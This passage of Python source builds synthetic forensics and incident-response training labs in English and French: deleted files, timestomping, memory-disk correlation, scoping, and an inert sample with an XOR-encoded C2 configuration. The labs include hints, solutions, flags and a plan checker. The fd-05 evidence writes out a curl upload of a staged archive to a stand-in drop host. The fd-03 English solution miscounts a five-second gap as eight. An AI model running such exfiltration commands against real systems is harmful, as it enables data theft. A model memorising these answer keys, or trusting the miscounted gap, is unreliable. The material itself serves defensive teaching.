    ev.lab(id="fd-02", title=T("Deleted is not erased", "Supprimé n'est pas effacé"), mode="semi-guided", level=5, skills=["forensics"], tools=["strings"], minutes=15,
           domain="forensics", env="synthetic", concepts=["inodes", "deletion", "carving", "evidence_mapping"],
           objective=T("Find deleted entries in filesystem metadata and map carved data back to the file it came from.",
                       "Trouve les entrées supprimées dans les métadonnées et rattache des données récupérées au fichier d'origine."),
           steps=T(["Which inodes are marked deleted, and when?", "carve_map.txt: which carved block belongs to which inode?", "strings carved/<block>: what did the file say?"],
                   ["Quels inodes sont marqués supprimés, et quand ?", "carve_map.txt : quel bloc récupéré appartient à quel inode ?", "strings carved/<bloc> : que disait le fichier ?"]),
           hints=T(["Deleting removes the name and marks space free; the bytes often stay until overwritten.", "Match carved blocks to inodes by size and the mapping notes.", "Only one block maps to a deleted configuration file."],
                   ["Supprimer retire le nom et libère la place ; les octets restent souvent jusqu'à réécriture.", "Rattache les blocs aux inodes par taille et notes de correspondance.", "Un seul bloc correspond à un fichier de configuration supprimé."]),
           solution=T("Two inodes are deleted: stage.tgz at 14:21:40 and x.conf at 14:22:05, seconds apart (cleanup). carve_map ties block 0442 to inode 1212 (x.conf); strings shows its content: a relay host archive-drop.example.invalid and the flag line. Block 0510 is unallocated and matches no inode: report it as unattributed. Deletion removes names, not necessarily data; attributing carved data to a file needs evidence (size, journal, offsets), stated in the report.",
                      "Deux inodes sont supprimés : stage.tgz à 14:21:40 et x.conf à 14:22:05, à quelques secondes (nettoyage). carve_map relie le bloc 0442 à l'inode 1212 (x.conf) ; strings montre un hôte relais archive-drop.example.invalid et la ligne du drapeau. Le bloc 0510 ne correspond à aucun inode : à signaler comme non attribué."),
           flag="MOBSEC{deleted_but_carved}")


def mem_disk_correlation():
    ev.write("fd-03", "memory/pslist.txt", "PID   PPID  USER   START     NAME\n1     0     root   08:00:00  init\n880   1     root   08:00:05  sshd\n"
                                           "2190  880   rania  14:02:42  sshd\n2195  2190  rania  14:02:43  bash\n2210  2195  rania  14:06:03  sync-helper\n3001  1     www    09:00:00  nginx\n")
    ev.write("fd-03", "memory/netscan.txt", "PID   LOCAL              REMOTE                STATE\n880   0.0.0.0:22         -                     LISTEN\n"
                                            "2190  10.0.0.7:22        198.51.100.50:51122   ESTABLISHED\n2210  10.0.0.7:40112     203.0.113.200:443     ESTABLISHED\n")
    ev.write("fd-03", "disk/bodyfile.csv", "path,size,mtime,crtime\n/tmp/.x.sh,377,14:05:12,14:05:12\n/home/rania/.local/bin/sync-helper,18320,14:05:58,14:05:58\n/var/www/index.html,2100,09:00:00,2026-10-01\n")
    ev.write("fd-03", "auth.log", "Dec 16 14:02:41 srv sshd[2190]: Accepted password for rania from 198.51.100.50 port 51122 ssh2\n"
                                  "Dec 16 11:15:03 srv sshd[1800]: Accepted publickey for rania from 192.0.2.44 port 50201 ssh2\n")
    ev.write("fd-03", "README.txt", "Synthetic memory-analysis output and disk metadata from one server, plus the authentication log. The process\n"
                                    "connected to 203.0.113.200: from which address did the session that started it come? Flag: MOBSEC{<address>}.\n")
    ev.lab(id="fd-03", title=T("Memory meets disk", "La mémoire rencontre le disque"), mode="semi-guided", level=6, skills=["forensics", "logs"], tools=[], minutes=20,
           domain="forensics", env="synthetic", concepts=["process_tree", "session_attribution", "memory_disk_correlation"],
           objective=T("Follow a process up its parent chain to a session, and confirm it with disk and authentication evidence.",
                       "Remonte la chaîne de parents d'un processus jusqu'à une session, et confirme-la avec les preuves disque et authentification."),
           steps=T(["netscan.txt: which PID holds the connection?", "pslist.txt: follow its parents up to the sshd session", "netscan again: where does that session come from? Check auth.log", "bodyfile: when was the program written?"],
                   ["netscan.txt : quel PID tient la connexion ?", "pslist.txt : remonte ses parents jusqu'à la session sshd", "netscan encore : d'où vient cette session ? Vérifie auth.log", "bodyfile : quand le programme a-t-il été écrit ?"]),
           hints=T(["PPID is the parent's PID.", "The per-connection sshd process (not the listener) holds the client's address.", "rania has two sessions today; only one is the parent of the process."],
                   ["PPID est le PID du parent.", "Le sshd propre à la connexion (pas l'écouteur) porte l'adresse du client.", "rania a deux sessions aujourd'hui ; une seule est parente du processus."]),
           solution=T("PID 2210 (sync-helper) holds the connection to 203.0.113.200:443. Its parent is bash 2195, whose parent is sshd 2190, the per-connection process whose socket comes from 198.51.100.50:51122; auth.log shows that session as a password login at 14:02:41. The disk shows sync-helper written at 14:05:58, eight seconds before the process started (14:06:03). rania's 11:15 key-based login from 192.0.2.44 is unrelated. Memory gives the live relationships, disk gives the file history, the log gives authentication: together they attribute the process.",
                      "Le PID 2210 (sync-helper) tient la connexion vers 203.0.113.200:443. Son parent est bash 2195, dont le parent est sshd 2190, le processus de connexion dont le socket vient de 198.51.100.50:51122 ; auth.log montre cette session comme connexion par mot de passe à 14:02:41. Le disque montre sync-helper écrit à 14:05:58, cinq secondes avant le démarrage. La connexion par clé de 11:15 depuis 192.0.2.44 n'a rien à voir."),
           flag="MOBSEC{198.51.100.50}")


def timestomp():
    ev.write("fd-04", "disk/bodyfile.csv", "path,size,mtime,atime,ctime,crtime\n/usr/local/bin/backupd,24576,2019-03-04 10:00:00,2026-12-16 15:02:00,2026-12-16 14:07:12,2026-12-16 14:07:10\n"
                                           "/usr/local/bin/rotate,9120,2025-06-01 08:00:00,2026-12-16 03:00:00,2025-06-01 08:00:00,2025-06-01 08:00:00\n")
    ev.write("fd-04", "disk/journal.txt", "2026-12-16 14:07:10 inode 5521 allocated (/usr/local/bin/backupd)\n2026-12-16 14:07:12 inode 5521 times set by utime()\n")
    ev.write("fd-04", "memory/pslist.txt", "PID   START      NAME\n4410  14:07:30   backupd\n")
    ev.write("fd-04", "notes.txt", "Administrator: 'backupd has been there since 2019, it is ours.'\n")
    ev.write("fd-04", "README.txt", "Synthetic disk metadata, a filesystem journal excerpt and memory output. The administrator says a program is old.\n"
                                    "When did it really appear on disk? Flag: MOBSEC{<HH:MM:SS>} (UTC, Dec 16).\n")
    ev.lab(id="fd-04", title=T("Older than it looks?", "Plus vieux qu'il n'y paraît ?"), mode="unguided", level=7, skills=["forensics"], tools=[], minutes=20,
           domain="forensics", env="synthetic", concepts=["timestamp_manipulation", "evidence_validation", "journal", "corroboration"],
           objective=T("Validate a timestamp against independent evidence and decide which to trust.", "Valide un horodatage face à des preuves indépendantes et décide lequel croire."),
           steps={}, hints=T(["Some times can be set by any program, others are kept by the filesystem itself.", "Compare all four times of the file, and with a normal file nearby.",
                              "An independent record of the allocation settles it."],
                             ["Certaines heures peuvent être réglées par n'importe quel programme, d'autres sont tenues par le système de fichiers.", "Compare les quatre heures du fichier, et avec un fichier normal voisin.",
                              "Un enregistrement indépendant de l'allocation tranche."]),
           solution=T("backupd's mtime says 2019, but its creation time is 2026-12-16 14:07:10 and its ctime 14:07:12; the journal shows inode 5521 allocated at 14:07:10 and its times set by utime() two seconds later: the 2019 mtime was written on purpose (timestomping). Memory shows the process starting at 14:07:30. A genuinely old file such as rotate has consistent times. Conclusion with confidence: the program appeared at 14:07:10 on Dec 16; the administrator's statement is contradicted by three independent sources.",
                      "Le mtime de backupd dit 2019, mais sa création est le 16/12 à 14:07:10 et son ctime 14:07:12 ; le journal montre l'inode 5521 alloué à 14:07:10 et ses heures réglées par utime() deux secondes après : le mtime 2019 a été écrit exprès. La mémoire montre le démarrage à 14:07:30. Un vrai vieux fichier comme rotate a des heures cohérentes. Conclusion : apparu à 14:07:10 ; l'affirmation de l'administrateur est contredite par trois sources."),
           flag="MOBSEC{14:07:10}")


def forensic_case():
    archives = {"/tmp/.s/stage.tgz": "a" * 0, "/var/backups/daily.tgz": "", "/home/rania/photos.tgz": ""}
    hashes = {p: hashlib.sha256(p.encode() + b"evidence").hexdigest() for p in archives}
    ev.write("fd-05", "evidence/hashes.txt", "".join(f"{h}  {p}\n" for p, h in hashes.items()))
    ev.write("fd-05", "evidence/disk/bodyfile.csv", "path,size,mtime,crtime\n/tmp/.s/stage.tgz,31457280,14:20:55,14:20:10\n/var/backups/daily.tgz,52428800,03:00:00,03:00:00\n"
                                                    "/home/rania/photos.tgz,10485760,2026-11-20,2026-11-20\n/home/rania/.local/bin/sync-helper,18320,14:05:58,14:05:58\n")
    ev.write("fd-05", "evidence/memory/pslist.txt", "PID   PPID  USER   START     NAME   ARGS\n2210  2195  rania  14:06:03  sync-helper  -\n"
                                                    "2290  2210  rania  14:20:09  tar    czf /tmp/.s/stage.tgz /srv/finance\n2301  2210  rania  14:21:02  curl   -T /tmp/.s/stage.tgz https://archive-drop.example.invalid/u\n")
    ev.write("fd-05", "evidence/memory/netscan.txt", "PID   REMOTE                STATE\n2210  203.0.113.200:443     ESTABLISHED\n2301  203.0.113.201:443     CLOSED\n")
    ev.write("fd-05", "evidence/auth.log", "Dec 16 14:02:41 srv sshd[2190]: Accepted password for rania from 198.51.100.50 port 51122 ssh2\n")
    ev.write("fd-05", "evidence/proxy.log", "14:21:03 srv PUT https://archive-drop.example.invalid/u 201 bytes_out=31457280\n")
    ev.write("fd-05", "forensic_report.md", template("Forensic report", [("Evidence and integrity", "each item examined and its reference (hash or file)"),
                                                                         ("Timeline", "times in UTC with their source"), ("Findings", "what happened, supported by which evidence"),
                                                                         ("Confidence and limitations", "what is certain, what is inferred, what is unknown"),
                                                                         ("Recommendations", "containment, recovery, further collection")]))
    ev.write("fd-05", "form_check.py", FORM_CHECK)
    ev.write("fd-05", "README.txt", "A synthetic evidence package (disk metadata, memory-tool output, logs, an evidence hash list) from a server. Reconstruct what\n"
                                    "happened. Deliverables: checkpoints in the app; forensic_report.md (python3 form_check.py forensic_report.md 'Evidence and\n"
                                    "integrity' Timeline Findings 'Confidence and limitations' Recommendations). Flag: MOBSEC{<first 12 characters of the SHA-256\n"
                                    "recorded for the archive that left the server>}.\n")
    flag = "MOBSEC{" + hashes["/tmp/.s/stage.tgz"][:12] + "}"
    ev.lab(id="fd-05", title=T("The finance folder", "Le dossier finance"), mode="unguided", level=7, skills=["forensics", "logs", "networking"], tools=[], minutes=45,
           domain="forensics", env="synthetic", mixed=True, simulation=True, concepts=["memory_disk_correlation", "staging", "exfiltration", "evidence_references", "confidence"],
           objective=T("Reconstruct an intrusion from disk, memory and logs, reference the evidence precisely, and state confidence and limits.",
                       "Reconstitue une intrusion depuis disque, mémoire et journaux, référence précisément les preuves, et dis confiance et limites."),
           steps={}, hints=T(["Build the chain from the login to the last network event, one source per link.", "Memory shows what each process was asked to do; disk shows what it left behind.",
                              "Several archives exist; only one was created and sent during the incident."],
                             ["Bâtis la chaîne de la connexion au dernier événement réseau, une source par maillon.", "La mémoire montre ce qu'on a demandé à chaque processus ; le disque ce qu'il a laissé.",
                              "Plusieurs archives existent ; une seule a été créée et envoyée pendant l'incident."]),
           solution=T("14:02:41 password login as rania from 198.51.100.50 (auth.log). 14:05:58 sync-helper written (bodyfile); 14:06:03 started (pslist), connected to 203.0.113.200 (netscan). 14:20:09 its child tar packs /srv/finance into /tmp/.s/stage.tgz (pslist args; bodyfile crtime 14:20:10, 30 MB). 14:21:02 curl uploads it to archive-drop.example.invalid; the proxy records a 30 MB PUT at 14:21:03. The archive's recorded hash identifies the exfiltrated evidence item; the daily backup and photos archives predate the incident. Limitations: synthetic tool output, no memory or disk image, contents of the upload not observed beyond its size.",
                      "14:02:41 connexion par mot de passe de rania depuis 198.51.100.50. 14:05:58 sync-helper écrit ; 14:06:03 démarré, connecté à 203.0.113.200. 14:20:09 son enfant tar emballe /srv/finance dans /tmp/.s/stage.tgz (30 Mo). 14:21:02 curl l'envoie vers archive-drop.example.invalid ; le proxy note un PUT de 30 Mo à 14:21:03. L'empreinte enregistrée de cette archive identifie la preuve ; les autres archives sont antérieures. Limites : sorties synthétiques, pas d'image."),
           flag=flag,
           stages=[mx.stage("start", "Which process started the activity on the server? (name)", "Quel processus a lancé l'activité sur le serveur ? (nom)", ["sync-helper"]),
                   mx.stage("what", "Which folder was packed? (full path)", "Quel dossier a été emballé ? (chemin complet)", ["/srv/finance"]),
                   mx.stage("where", "Where did the archive go? (host)", "Où est partie l'archive ? (hôte)", ["archive-drop.example.invalid"])])


# ---------------------------------------------------------------- incident response ----

def ir_scoping():
    r = random.Random(907)
    hosts = [f"WS-{i:02d}" for i in range(1, 13)]
    edr = []
    for h in hosts:
        for _ in range(r.randint(3, 6)):
            edr.append({"host": h, "time": soc.hms(soc.DAY + r.randint(8 * 3600, 17 * 3600)), "process": r.choice(["outlook.exe", "teams.exe", "excel.exe"]), "sha256": "benign"})
    bad = "e3b9f1c2a7d4"
    for h, t in (("WS-03", "09:12:00"), ("WS-07", "09:40:10")):
        edr.append({"host": h, "time": t, "process": "invoice_viewer.exe", "sha256": bad})
    edr.sort(key=lambda e: (e["time"], e["host"]))
    ev.write("ir-01", "edr.jsonl", soc.jl(edr))
    ev.write("ir-01", "auth.log", "09:30:02 WS-03 -> FS-01 logon user=lena (network)\n09:55:40 WS-07 -> WS-11 logon user=lena (remote desktop)\n"
                                  "10:02:13 WS-05 -> FS-01 logon user=omar (network)\n")
    ev.write("ir-01", "proxy.log", "09:12:40 WS-03 GET https://cdn-invoice-check.example.invalid/gate.php 200\n09:41:01 WS-07 GET https://cdn-invoice-check.example.invalid/gate.php 200\n")
    ev.write("ir-01", "ticket.txt", "Alert: invoice_viewer.exe (hash e3b9f1c2a7d4…) flagged on WS-03. lena's account is the one used on WS-03 this morning.\n")
    ev.write("ir-01", "README.txt", "Scope the incident: which machines show the malicious file running, or a logon with the account it ran under, after it ran?\n"
                                    "Flag: MOBSEC{<host names, sorted, joined by ->} (include file servers if they qualify).\n")
    ev.lab(id="ir-01", title=T("How far did it go?", "Jusqu'où est-ce allé ?"), mode="semi-guided", level=5, skills=["soc", "logs"], tools=["jq"], minutes=20,
           domain="incident-response", env="synthetic", concepts=["scoping", "affected_assets", "lateral_movement", "containment_set"],
           objective=T("Determine an incident's scope from endpoint, authentication and proxy evidence, to decide what to contain.",
                       "Détermine le périmètre d'un incident à partir des preuves poste, authentification et proxy, pour décider quoi confiner."),
           steps=T(["Find every host where the malicious hash ran (edr.jsonl)", "Which account was used there, and where did it log on afterwards (auth.log)?", "Does the proxy confirm the same activity?",
                    "List the hosts to contain, sorted"],
                   ["Trouve chaque machine où l'empreinte malveillante a tourné (edr.jsonl)", "Quel compte y était utilisé, et où s'est-il connecté ensuite (auth.log) ?", "Le proxy confirme-t-il la même activité ?",
                    "Liste les machines à confiner, triées"]),
           hints=T(["Start from the indicator, not from the alert's single host.", "An account used on an infected host is exposed; follow its logons after the infection time.", "omar's logon is unrelated to the indicator."],
                   ["Pars de l'indicateur, pas de la seule machine de l'alerte.", "Un compte utilisé sur une machine infectée est exposé ; suis ses connexions après l'infection.", "La connexion d'omar n'a rien à voir avec l'indicateur."]),
           solution=T("The hash ran on WS-03 (09:12) and WS-07 (09:40), both contacting cdn-invoice-check.example.invalid (proxy). lena's account, exposed on WS-03, then logs on to FS-01 at 09:30 and from WS-07 to WS-11 by remote desktop at 09:55. Scope: FS-01, WS-03, WS-07, WS-11 (WS-11 has no execution yet but was reached with the exposed account). omar's logon to FS-01 is normal activity. Containment: isolate the four, reset lena's credentials, block the domain, then hunt the hash fleet-wide.",
                      "L'empreinte a tourné sur WS-03 (09:12) et WS-07 (09:40), toutes deux en contact avec cdn-invoice-check.example.invalid. Le compte de lena, exposé sur WS-03, se connecte à FS-01 à 09:30 et de WS-07 vers WS-11 en bureau à distance à 09:55. Périmètre : FS-01, WS-03, WS-07, WS-11. La connexion d'omar est normale. Confinement : isoler les quatre, réinitialiser lena, bloquer le domaine, chercher l'empreinte partout."),
           flag="MOBSEC{FS-01-WS-03-WS-07-WS-11}")


ACTIONS_CHECK = r'''#!/usr/bin/env python3
"""Evaluates response_plan.txt (one action id per line, in the order you would do them) against what the
evidence supports. Prints what is right, missing, harmful or out of order, and a code when the plan is sound."""
import hashlib, json
LAB = "mx-ir1"
plan = [l.split("#")[0].strip() for l in open("response_plan.txt") if l.split("#")[0].strip()]
required = ["A01", "A02", "A04", "A05", "A07", "A09"]
harmful = ["A03", "A06", "A10", "A12"]
before = [("A02", "A08")]  # capture memory before reimaging
checks = [(f"includes {a}", a in plan) for a in required] + [(f"avoids {a}", a not in plan) for a in harmful]
checks += [(f"{x} before {y}", x in plan and (y not in plan or plan.index(x) < plan.index(y))) for x, y in before]
for name, ok in checks:
    print(f"{'ok ' if ok else 'FAIL'}  {name}")
results = [ok for _, ok in checks]
print("verification code:", hashlib.sha256(f"{LAB}:{json.dumps(results)}".encode()).hexdigest()[:12]) if all(results) else print("not yet")
'''


def cross_investigation():
    cfg = bytes(b ^ 0x5C for b in json.dumps({"c2": "pulse-metrics.example.invalid", "targets": ["FS-02:/finance"], "sleep": 600}).encode())
    sample = blob_with_strings(910, ["UpdaterSvc 3.1", "decrypt_config"], size=3000) + b"CFG1" + cfg + b"\x00" * 16
    ev.write("mx-ir1", "evidence/sample/updater.bin", sample)
    ev.write("mx-ir1", "evidence/sample/static_analysis.txt",
             "Pre-generated static analysis (nothing executed):\nformat: x86-64 ELF (inert training sample: random bytes plus the strings below)\n"
             "strings: UpdaterSvc 3.1, decrypt_config, CFG1\nfunction decrypt_config (listing excerpt):\n"
             "  lea  rsi,[rip+cfg]      ; bytes after the CFG1 marker, up to the zero padding\n  mov  ecx,len\n.loop:\n  xor  byte ptr [rsi],0x5c\n  inc  rsi\n  loop .loop\n")
    ev.write("mx-ir1", "evidence/alerts.jsonl", soc.jl([{"time": "09:03:10", "host": "WS-21", "rule": "Unsigned binary started from Downloads", "severity": "medium", "file": "updater.bin"}]))
    ev.write("mx-ir1", "evidence/auth.log", "09:01:55 WS-21 logon user=tobi (interactive)\n09:38:44 WS-21 -> FS-02 logon user=tobi (network)\n10:30:00 WS-30 -> FS-02 logon user=nadia (network)\n")
    ev.write("mx-ir1", "evidence/memory_WS-21/pslist.txt", "PID   PPID  START     NAME\n5120  4410  09:03:09  updater.bin\n5188  5120  09:39:02  robocopy  \\\\FS-02\\finance C:\\Users\\Public\\f\n"
                                                         "5203  5120  09:47:30  tar  -czf C:\\Users\\Public\\f.tgz C:\\Users\\Public\\f\n")
    ev.write("mx-ir1", "evidence/memory_WS-21/netscan.txt", "PID   REMOTE                    STATE\n5120  198.51.100.77:443         ESTABLISHED\n")
    ev.write("mx-ir1", "evidence/disk_WS-21/timeline.csv", "time,event,path\n08:58:40,created,C:\\Users\\tobi\\Downloads\\updater.bin\n09:03:09,executed,C:\\Users\\tobi\\Downloads\\updater.bin\n"
                                                           "09:47:31,created,C:\\Users\\Public\\f.tgz\n09:52:15,deleted,C:\\Users\\Public\\f.tgz\n")
    ev.write("mx-ir1", "evidence/proxy.log", "08:58:39 WS-21 GET https://download-updates.example.invalid/updater.bin 200\n09:03:11 WS-21 CONNECT pulse-metrics.example.invalid:443 (198.51.100.77)\n"
                                             "09:50:02 WS-21 POST https://pulse-metrics.example.invalid/u 200 bytes_out=28311552\n")
    ev.write("mx-ir1", "evidence/incident_notes.txt", "Helpdesk 09:20: user says the 'printer updater' asked for nothing, probably fine. Ticket left open.\n")
    ev.write("mx-ir1", "actions_catalog.txt", "\n".join([
        "A01 Isolate WS-21 from the network (keep it powered on)", "A02 Capture WS-21's memory", "A03 Power off WS-21 immediately",
        "A04 Reset tobi's password and revoke his sessions", "A05 Block pulse-metrics.example.invalid and 198.51.100.77 at the proxy and firewall",
        "A06 Delete updater.bin from WS-21 before hashing it", "A07 Review FS-02 access logs for the finance share and notify its data owner",
        "A08 Reimage WS-21", "A09 Hunt for updater.bin's hash and the domain on every host", "A10 Disable every account in the company",
        "A11 Send the sample to a public online scanner", "A12 Restore FS-02 from last month's backup over the current data"]) + "\n")
    ev.write("mx-ir1", "response_plan.txt", "# one action id per line, in order (see actions_catalog.txt); check with: python3 actions_check.py\n")
    ev.write("mx-ir1", "actions_check.py", ACTIONS_CHECK)
    ev.write("mx-ir1", "incident_report.md", template("Incident report", [("Summary", "what happened, in three sentences"), ("Timeline", "times with their source"),
                                                                         ("Supported versus uncertain", "what the evidence proves, what it only suggests, what is unknown"),
                                                                         ("Scope and impact", "hosts, accounts, data"), ("Response", "your plan and why its order matters")]))
    ev.write("mx-ir1", "form_check.py", FORM_CHECK)
    flag = "MOBSEC{ir_" + code_for("mx-ir1", [True] * 11) + "}"
    ev.write("mx-ir1", "README.txt", "Thursday 10:15. One medium alert, an open helpdesk ticket, and the evidence the team collected (synthetic; the sample is inert).\n"
                                     "Deliverables: checkpoints in the app; incident_report.md (python3 form_check.py incident_report.md Summary Timeline\n"
                                     "'Supported versus uncertain' 'Scope and impact' Response); response_plan.txt checked by python3 actions_check.py.\n"
                                     "Flag: MOBSEC{ir_<code printed when the plan is sound>}.\n")
    ev.lab(id="mx-ir1", title=T("Thursday's alert", "L'alerte de jeudi"), mode="unguided", level=7, skills=["soc", "malware", "reversing", "forensics", "logs"], tools=["strings", "python3"],
           minutes=60, domain="incident-response", env="synthetic", mixed=True, simulation=True,
           concepts=["triage", "static_analysis", "config_decoding", "memory_disk_correlation", "scoping", "response_ordering"],
           objective=T("Connect an alert, an inert sample's analysis, memory and disk evidence, logs and notes into one account of what happened, and choose a sound response.",
                       "Relie une alerte, l'analyse d'un échantillon inerte, des preuves mémoire et disque, des journaux et des notes en un récit, et choisis une réponse juste."),
           steps={}, hints=T(["The helpdesk note is not evidence; the timeline is. Start from the alert's host and time.", "The sample's configuration is protected by the routine its analysis shows; decoding it tells you where to look next.",
                              "Order matters in the response: some actions destroy the evidence others need."],
                             ["La note du support n'est pas une preuve ; la chronologie l'est. Pars de la machine et de l'heure de l'alerte.", "La configuration de l'échantillon est protégée par la routine que montre son analyse ; la décoder dit où regarder ensuite.",
                              "L'ordre compte dans la réponse : certaines actions détruisent les preuves dont d'autres ont besoin."]),
           solution=T("08:58 tobi downloads updater.bin (proxy, disk); 09:03 it runs and the alert fires; it connects to 198.51.100.77, which the proxy names pulse-metrics.example.invalid. Decoding the bytes after CFG1 with XOR 0x5c (the decrypt_config routine) gives that C2, a 600-second sleep and the target FS-02:/finance. 09:38 tobi's account logs on to FS-02 from WS-21; 09:39 robocopy (child of updater.bin) copies the finance share; 09:47 tar packs it; 09:50 28 MB are POSTed to the C2; 09:52 the archive is deleted. Supported: execution, C2, copy, upload of 28 MB. Uncertain: exactly which files left (archive deleted, contents not recovered). nadia's FS-02 logon is routine. Sound plan: isolate WS-21 powered on (A01), capture memory (A02) before any reimage (A08), reset tobi (A04), block the C2 (A05), review FS-02 and notify the data owner (A07), hunt fleet-wide (A09); not power-off, delete-before-hash, company-wide lockout or blind restore; a public scanner (A11) is a judgement call the checker neither requires nor forbids.",
                      "08:58 tobi télécharge updater.bin ; 09:03 il tourne et l'alerte part ; il contacte 198.51.100.77, que le proxy nomme pulse-metrics.example.invalid. Décoder les octets après CFG1 par XOR 0x5c donne ce C2, un sommeil de 600 s et la cible FS-02:/finance. 09:38 le compte de tobi se connecte à FS-02 ; 09:39 robocopy copie le partage finance ; 09:47 tar l'emballe ; 09:50 28 Mo partent vers le C2 ; 09:52 l'archive est supprimée. Établi : exécution, C2, copie, envoi de 28 Mo. Incertain : quels fichiers exactement. Plan juste : isoler sans éteindre, capturer la mémoire avant toute réinstallation, réinitialiser tobi, bloquer le C2, revoir FS-02 et prévenir le propriétaire, chasser partout."),
           flag=flag,
           stages=[mx.stage("c2", "Where does the sample report to? (host name, from its configuration)", "Où l'échantillon rend-il compte ? (nom d'hôte, d'après sa configuration)", ["pulse-metrics.example.invalid"]),
                   mx.stage("reach", "Which other machine did it reach, and with whose account? (HOST_user)", "Quelle autre machine a-t-il atteinte, et avec quel compte ? (MACHINE_utilisateur)", ["FS-02_tobi", "fs-02_tobi"]),
                   mx.stage("left", "How many bytes left, according to the proxy?", "Combien d'octets sont sortis, d'après le proxy ?", ["28311552"])])


if __name__ == "__main__":
    build(IDS, [triage_sample, behaviour_report, layered_script, re_beginner, re_developing, re_intermediate, re_advanced, re_professional,
                fs_timeline, deleted_files, mem_disk_correlation, timestomp, forensic_case, ir_scoping, cross_investigation])
